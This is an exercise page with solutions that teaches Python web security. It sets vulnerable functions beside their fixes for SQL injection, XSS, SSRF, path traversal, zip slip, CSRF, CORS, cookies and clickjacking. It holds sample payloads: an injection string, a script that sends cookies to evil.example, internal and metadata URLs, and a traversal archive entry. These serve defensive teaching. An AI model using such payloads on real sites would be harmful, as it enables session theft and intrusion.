# Web Vulnerabilities: Exercises

These problems go with the [Web Vulnerabilities lesson](README.md). Try each one before opening its solution.

## Problems

### Common Web Vulnerabilities in Python

<details>
<summary>Setup code for these problems (copied from the lesson)</summary>

```python
import sqlite3
import html
import ipaddress, socket
from urllib.parse import urlparse
import tempfile
from pathlib import Path
import io, zipfile, tempfile
import re, time

db = sqlite3.connect(":memory:")
db.executescript("""
CREATE TABLE users (name TEXT, password_hash TEXT, is_admin INT);
INSERT INTO users VALUES ('ada', 'hash-a', 0), ('root', 'hash-root', 1);
""")

def find_user_vulnerable(name: str):
    sql = f"SELECT name, is_admin FROM users WHERE name = '{name}'"      # string pasted in
    return db.execute(sql).fetchall()

def find_user_safe(name: str):
    return db.execute("SELECT name, is_admin FROM users WHERE name = ?", (name,)).fetchall()   # placeholder

attack = "x' OR '1'='1"
# [('ada', 0)]
# [('ada', 0), ('root', 1)]
# []

comment = '<script>fetch("https://evil.example/steal?c=" + document.cookie)</script>'

def page_vulnerable(c: str) -> str:
    return f"<div class='comment'>{c}</div>"

def page_safe(c: str) -> str:
    return f"<div class='comment'>{html.escape(c)}</div>"       # < > & " ' become harmless entities

# <div class='comment'><script>fetch("https://
# <div class='comment'>&lt;script&gt;fetch(&quot;https://evil.example/steal?c=&quot; + document.cookie)&lt;/script&gt;</div>

def is_safe_url(url: str) -> bool:
    parts = urlparse(url)
    if parts.scheme not in {"http", "https"}:            # no file://, gopher://, ftp://
        return False
    host = parts.hostname
    if not host:
        return False
    try:
        addresses = {info[4][0] for info in socket.getaddrinfo(host, parts.port or 443)}   # resolve names too
    except socket.gaierror:
        return False
    for addr in addresses:
        ip = ipaddress.ip_address(addr)
        if not ip.is_global or ip.is_multicast or ip.is_reserved:     # only ordinary public addresses
            return False
    return True

for url in ["http://169.254.169.254/latest/meta-data/",      # cloud metadata
            "http://127.0.0.1:6379/",                        # loopback service
            "http://localhost/admin",                        # name that resolves to loopback
            "http://10.0.0.5/internal",                      # private range
            "file:///etc/passwd",                            # wrong scheme
            "http://93.184.216.34/page"]:                    # a public address
    print(f"{is_safe_url(url)!s:<5} {url}")
# False http://169.254.169.254/latest/meta-data/
# False http://127.0.0.1:6379/
# False http://localhost/admin
# False http://10.0.0.5/internal
# False file:///etc/passwd
# True  http://93.184.216.34/page

base = Path(tempfile.mkdtemp()) / "uploads"
base.mkdir()
(base / "report.txt").write_text("quarterly numbers")
(base.parent / "secret.txt").write_text("TOP SECRET")                 # a file OUTSIDE the uploads folder

def read_vulnerable(name: str) -> str:
    return (base / name).read_text()

def read_safe(name: str) -> str:
    target = (base / name).resolve()                                   # collapse '..' and follow symlinks
    if not target.is_relative_to(base.resolve()):                      # must still live under base
        raise PermissionError("path escapes upload folder")
    return target.read_text()

# quarterly numbers
# TOP SECRET
# quarterly numbers
try:
    read_safe("../secret.txt")
except PermissionError as e:
    print("blocked:", e)
# blocked: path escapes upload folder

buf = io.BytesIO()
with zipfile.ZipFile(buf, "w") as z:
    z.writestr("ok.txt", "fine")
    z.writestr("../evil.txt", "written outside the folder!")

def safe_extract(data: bytes, dest: Path) -> list[str]:
    extracted = []
    dest = dest.resolve()
    with zipfile.ZipFile(io.BytesIO(data)) as z:
        for member in z.namelist():
            target = (dest / member).resolve()
            if not target.is_relative_to(dest):
                raise PermissionError(f"unsafe path in archive: {member}")
            extracted.append(member)
        z.extractall(dest)
    return extracted

dest = Path(tempfile.mkdtemp()) / "out"
dest.mkdir()
try:
    safe_extract(buf.getvalue(), dest)
except PermissionError as e:
    print(e)
# unsafe path in archive: ../evil.txt
# []

def safe_next(target: str, default: str = "/") -> str:
    parts = urlparse(target)
    if parts.scheme or parts.netloc:                      # absolute URL or //host: reject
        return default
    if not target.startswith("/") or target.startswith("//") or "\\" in target:
        return default
    return target

# ['/dashboard', '/', '/', '/', '/']

def update_profile_vulnerable(user: dict, payload: dict) -> dict:
    user.update(payload)                                 # whatever the client sent
    return user

ALLOWED_FIELDS = {"display_name", "bio"}

def update_profile_safe(user: dict, payload: dict) -> dict:
    user.update({k: v for k, v in payload.items() if k in ALLOWED_FIELDS})
    return user

evil = {"bio": "hi", "is_admin": True}
# {'display_name': 'Ada', 'is_admin': True, 'bio': 'hi'}
# {'display_name': 'Ada', 'is_admin': False, 'bio': 'hi'}

def timed(pattern: str, text: str) -> float:
    rx = re.compile(pattern)
    start = time.perf_counter()
    rx.match(text)
    return time.perf_counter() - start

bad_input = "a" * 22 + "b"                                    # almost matches, then fails at the very end
slow = timed(r"(a+)+$", bad_input)                             # exponential backtracking
fast = timed(r"a+$", bad_input)                                # linear: no nested quantifier
# True
# (a+)+$ took about 150 ms for just 23 characters; each extra 'a' roughly doubles it       (time varies)
```

</details>

1. Fix this: `db.execute("SELECT * FROM posts ORDER BY " + sort_column)`. Why can't a placeholder help here?
2. Write `safe_filename(name)` that keeps only the final path component and allows letters, digits, dot, dash and underscore.
3. Using `is_safe_url`, decide for `http://[::1]/` and `http://0.0.0.0/`. Why does the second matter?
4. Write a Pydantic-free validator that accepts a payload only if its keys are a subset of `{"title", "body"}` and raises `ValueError` otherwise (stricter than silently dropping).
5. Explain why `"http://trusted.com.evil.example".startswith("http://trusted.com")` is a broken check, and what to do instead.
6. Make the unsafe regex `(a+)+$` safe while matching the same strings.

<details>
<summary>Solutions</summary>

1. ```python no-run
   ALLOWED_SORT = {"created", "title", "score"}
   def order_clause(sort_column: str) -> str:
       if sort_column not in ALLOWED_SORT:
           raise ValueError("bad sort column")
       return "SELECT * FROM posts ORDER BY " + sort_column        # safe: only allow-listed names reach the string
   print(order_clause("score"))
   # SELECT * FROM posts ORDER BY score
   ```
   Placeholders bind **values**; identifiers (column names) are part of the SQL structure and cannot be bound, so they must be allow-listed.
2. ```python no-run
   import re
   from pathlib import PurePosixPath
   def safe_filename(name: str) -> str:
       base = PurePosixPath(name.replace("\\", "/")).name
       base = re.sub(r"[^A-Za-z0-9._-]", "_", base).lstrip(".")
       return base or "file"
   print(safe_filename("../../etc/passwd"), safe_filename("my report (1).pdf"))
   # passwd my_report__1_.pdf
   ```
3. ```python no-run
   print(is_safe_url("http://[::1]/"), is_safe_url("http://0.0.0.0/"))
   # False False
   ```
   `0.0.0.0` is "this host" on many systems, so a request to it can reach local services; Python reports it as not globally reachable, so it is blocked too.
4. ```python no-run
   def strict_payload(payload: dict) -> dict:
       extra = set(payload) - {"title", "body"}
       if extra:
           raise ValueError(f"unexpected fields: {sorted(extra)}")
       return payload
   try:
       strict_payload({"title": "t", "is_admin": True})
   except ValueError as e:
       print(e)
   # unexpected fields: ['is_admin']
   ```
5. A string prefix test says nothing about the real host: `trusted.com.evil.example` begins with `trusted.com`. Parse the URL and compare `urlparse(url).hostname` to an allow-list of exact hosts (or exact registrable domains).
6. ```python no-run
   safe = re.compile(r"a+$")                  # one quantifier, no nesting, same language
   print(bool(safe.match("aaaa")), bool(safe.match("aaab")))
   # True False
   ```

</details>

### Browser Security

<details>
<summary>Setup code for these problems (copied from the lesson)</summary>

```python
from urllib.parse import urlsplit
import hashlib, hmac, secrets
from http.cookies import SimpleCookie

DEFAULT_PORTS = {"http": 80, "https": 443}

def origin(url: str) -> tuple:
    p = urlsplit(url)
    return (p.scheme, p.hostname, p.port or DEFAULT_PORTS[p.scheme])

def site(url: str) -> tuple:
    scheme, host, _ = origin(url)
    return (scheme, ".".join(host.split(".")[-2:]))       # simplification: real browsers use the Public Suffix List

base = "https://app.example.com/account"
for other in ["https://app.example.com:443/help", "http://app.example.com/",
              "https://api.example.com/", "https://app.example.com:8443/", "https://evil.test/"]:
    print(f"{other:<34} same-origin={origin(base) == origin(other)!s:<5} same-site={site(base) == site(other)}")
# https://app.example.com:443/help   same-origin=True  same-site=True
# http://app.example.com/            same-origin=False same-site=False
# https://api.example.com/           same-origin=False same-site=True
# https://app.example.com:8443/      same-origin=False same-site=True
# https://evil.test/                 same-origin=False same-site=False

SIMPLE_METHODS = {"GET", "HEAD", "POST"}
SIMPLE_TYPES = {"application/x-www-form-urlencoded", "multipart/form-data", "text/plain"}

def needs_preflight(method: str, headers: dict) -> bool:
    if method not in SIMPLE_METHODS:
        return True
    for name, value in headers.items():
        if name == "Content-Type":
            if value not in SIMPLE_TYPES:
                return True
        elif name not in {"Accept", "Accept-Language", "Content-Language"}:
            return True
    return False

# False
# True
# True

def can_read(page_origin: str, response_headers: dict, with_credentials: bool) -> bool:
    allow = response_headers.get("Access-Control-Allow-Origin")
    if with_credentials:                                    # cookies were sent
        return allow == page_origin and response_headers.get("Access-Control-Allow-Credentials") == "true"
    return allow in (page_origin, "*")

A = "https://app.example.com"
# False
# True
# False

ALLOWED = {"https://app.example.com", "https://admin.example.com"}

def cors_reflecting(origin_header: str) -> dict:           # VULNERABLE: trusts every website
    return {"Access-Control-Allow-Origin": origin_header, "Access-Control-Allow-Credentials": "true"}

def cors_allow_list(origin_header: str) -> dict:
    if origin_header not in ALLOWED:                       # exact match, never startswith or a loose regex
        return {}
    return {"Access-Control-Allow-Origin": origin_header, "Access-Control-Allow-Credentials": "true",
            "Vary": "Origin"}                              # so caches do not reuse it for another origin

evil = "https://evil.test"
# True
# False
# True

class Bank:
    def __init__(self, check_token=False, check_origin=False):
        self.sessions = {"sid-ada": "ada"}
        self.balance = {"ada": 100, "mallory": 0}
        self.check_token, self.check_origin = check_token, check_origin
        self.secret = secrets.token_bytes(32)

    def token_for(self, sid: str) -> str:                  # CSRF token bound to this session
        return hmac.new(self.secret, sid.encode(), hashlib.sha256).hexdigest()

    def transfer(self, cookies: dict, headers: dict, form: dict) -> str:
        user = self.sessions.get(cookies.get("sid"))
        if user is None:
            return "401 not logged in"
        if self.check_origin and headers.get("Origin") != "https://bank.test":
            return "403 wrong origin"
        if self.check_token and not hmac.compare_digest(form.get("csrf", ""), self.token_for(cookies["sid"])):
            return "403 bad token"
        amount = int(form["amount"])
        self.balance[user] -= amount
        self.balance[form["to"]] += amount
        return "200 ok"

def cookies_sent(samesite: str, cross_site: bool, method: str, top_level: bool) -> dict:
    cookie = {"sid": "sid-ada"}
    if not cross_site or samesite == "None":
        return cookie
    if samesite == "Lax" and top_level and method == "GET":
        return cookie
    return {}

def forged_post(bank: Bank, samesite: str) -> str:
    cookies = cookies_sent(samesite, cross_site=True, method="POST", top_level=True)
    return bank.transfer(cookies, {"Origin": "https://evil.test"}, {"to": "mallory", "amount": "50"})

naive = Bank()
# 200 ok {'ada': 50, 'mallory': 50}
for label, bank, samesite in [("SameSite=Lax", Bank(), "Lax"),
                              ("CSRF token", Bank(check_token=True), "None"),
                              ("Origin check", Bank(check_origin=True), "None")]:
    print(f"{label:<13} {forged_post(bank, samesite)}  ada={bank.balance['ada']}")
# SameSite=Lax  401 not logged in  ada=100
# CSRF token    403 bad token  ada=100
# Origin check  403 wrong origin  ada=100

bank = Bank(check_token=True, check_origin=True)
form = {"to": "mallory", "amount": "10", "csrf": bank.token_for("sid-ada")}
# 200 ok

# {'sid': 'sid-ada'}
# {}

c = SimpleCookie()
c["__Host-sid"] = "abc123"
morsel = c["__Host-sid"]
morsel["path"], morsel["secure"], morsel["httponly"], morsel["samesite"], morsel["max-age"] = "/", True, True, "Lax", 1800
# __Host-sid=abc123; HttpOnly; Max-Age=1800; Path=/; SameSite=Lax; Secure

def sent_to(cookie: dict, url: str) -> bool:
    p = urlsplit(url)
    host = p.hostname
    if cookie.get("domain"):
        if host != cookie["domain"] and not host.endswith("." + cookie["domain"]):
            return False
    elif host != cookie["set_by"]:
        return False                                        # host-only cookie
    return not (cookie.get("secure") and p.scheme != "https")

def script_can_read(cookie: dict) -> bool:
    return not cookie.get("httponly")

strict = {"set_by": "app.example.com", "secure": True, "httponly": True}
loose = {"set_by": "app.example.com", "domain": "example.com"}
for url in ["https://app.example.com/", "http://app.example.com/", "https://blog.example.com/", "https://badexample.com/"]:
    print(f"{url:<27} strict={sent_to(strict, url)!s:<5} loose={sent_to(loose, url)}")
# https://app.example.com/    strict=True  loose=True
# http://app.example.com/     strict=False loose=True
# https://blog.example.com/   strict=False loose=True
# https://badexample.com/     strict=False loose=False
# False True

def allow_request(method: str, headers: dict) -> bool:
    if method in {"GET", "HEAD", "OPTIONS"}:
        return True                                         # these must not change anything
    fetch_site = headers.get("Sec-Fetch-Site")
    if fetch_site is not None:
        return fetch_site in {"same-origin", "none"}
    return headers.get("Origin") == "https://bank.test"     # older browsers: fall back, and deny if unsure

print([allow_request("POST", h) for h in [{"Sec-Fetch-Site": "same-origin"}, {"Sec-Fetch-Site": "cross-site"},
                                           {"Sec-Fetch-Site": "same-site"}, {"Origin": "https://bank.test"}, {}]])
# [True, False, False, True, False]

def may_frame(headers: dict, page: str, framer: str) -> bool:
    csp = headers.get("Content-Security-Policy", "")
    for directive in csp.split(";"):
        words = directive.split()
        if words and words[0] == "frame-ancestors":         # when present, it replaces X-Frame-Options
            allowed = words[1:]
            return any((w == "'self'" and origin(framer) == origin(page)) or
                       (w.startswith("http") and origin(w) == origin(framer)) for w in allowed)
    xfo = headers.get("X-Frame-Options", "").upper()
    if xfo == "DENY":
        return False
    if xfo == "SAMEORIGIN":
        return origin(framer) == origin(page)
    return True                                             # no header: anyone may frame it

page = "https://bank.test/settings"
for headers in [{}, {"X-Frame-Options": "SAMEORIGIN"},
                {"Content-Security-Policy": "frame-ancestors 'none'"},
                {"Content-Security-Policy": "frame-ancestors 'self' https://partner.test"}]:
    print([may_frame(headers, page, f) for f in ["https://bank.test/", "https://partner.test/", "https://evil.test/"]])
# [True, True, True]
# [True, False, False]
# [False, False, False]
# [True, True, False]
```

</details>

1. Are `https://example.com` and `https://www.example.com` the same origin? The same site?
2. Write `is_allowed(origin_header)` that allows `https://app.example.com` and any port on `http://localhost`, without string prefix checks.
3. Show with `forged_post` that `SameSite=Strict` stops the attack even with no token.
4. A route `GET /unsubscribe?user=7` changes data. Show that `Lax` does not protect it, and say how to redesign it.
5. Write `check_cookie(name, attrs)` returning a list of problems for a session cookie.
6. Which `may_frame` result do you get with `X-Frame-Options: DENY` plus `frame-ancestors 'self'`, when the framer is the same origin? Why?

<details>
<summary>Solutions</summary>

1. ```python no-run
   a, b = "https://example.com", "https://www.example.com"
   print(origin(a) == origin(b), site(a) == site(b))
   # False True
   ```
2. ```python no-run
   def is_allowed(origin_header: str) -> bool:
       p = urlsplit(origin_header)
       if origin_header == "https://app.example.com":
           return True
       return p.scheme == "http" and p.hostname == "localhost"
   print(is_allowed("http://localhost:5173"), is_allowed("http://localhost.evil.test"))
   # True False
   ```
   Use the `localhost` rule only in development.
3. ```python no-run
   bank = Bank()
   print(forged_post(bank, "Strict"))
   # 401 not logged in
   ```
4. ```python no-run
   print(cookies_sent("Lax", cross_site=True, method="GET", top_level=True))
   # {'sid': 'sid-ada'}
   ```
   Make `GET` show a confirmation page and perform the change with a `POST` carrying a token. For email links, use a signed, single-purpose token in the link instead of the session.
5. ```python no-run
   def check_cookie(name: str, attrs: dict) -> list:
       problems = [f"missing {flag}" for flag in ("Secure", "HttpOnly", "SameSite") if flag not in attrs]
       if "Domain" in attrs:
           problems.append("Domain shares it with subdomains")
       if not name.startswith("__Host-"):
           problems.append("consider the __Host- prefix")
       return problems
   print(check_cookie("sid", {"Secure": True, "Domain": "example.com"}))
   # ['missing HttpOnly', 'missing SameSite', 'Domain shares it with subdomains', 'consider the __Host- prefix']
   ```
6. ```python no-run
   both = {"X-Frame-Options": "DENY", "Content-Security-Policy": "frame-ancestors 'self'"}
   print(may_frame(both, page, "https://bank.test/"))
   # True
   ```
   Browsers that support `frame-ancestors` use it and ignore `X-Frame-Options`; keep the two consistent.

</details>

[Lesson](README.md) · [Summary](summary.md)

<!-- go-deeper -->
**Go deeper (detailed step-by-step lessons):** [Common Web Vulnerabilities in Python](01-owasp-top-ten-in-python.md) · [Browser Security](02-browser-security-csrf-cors-cookies-clickjacking.md)
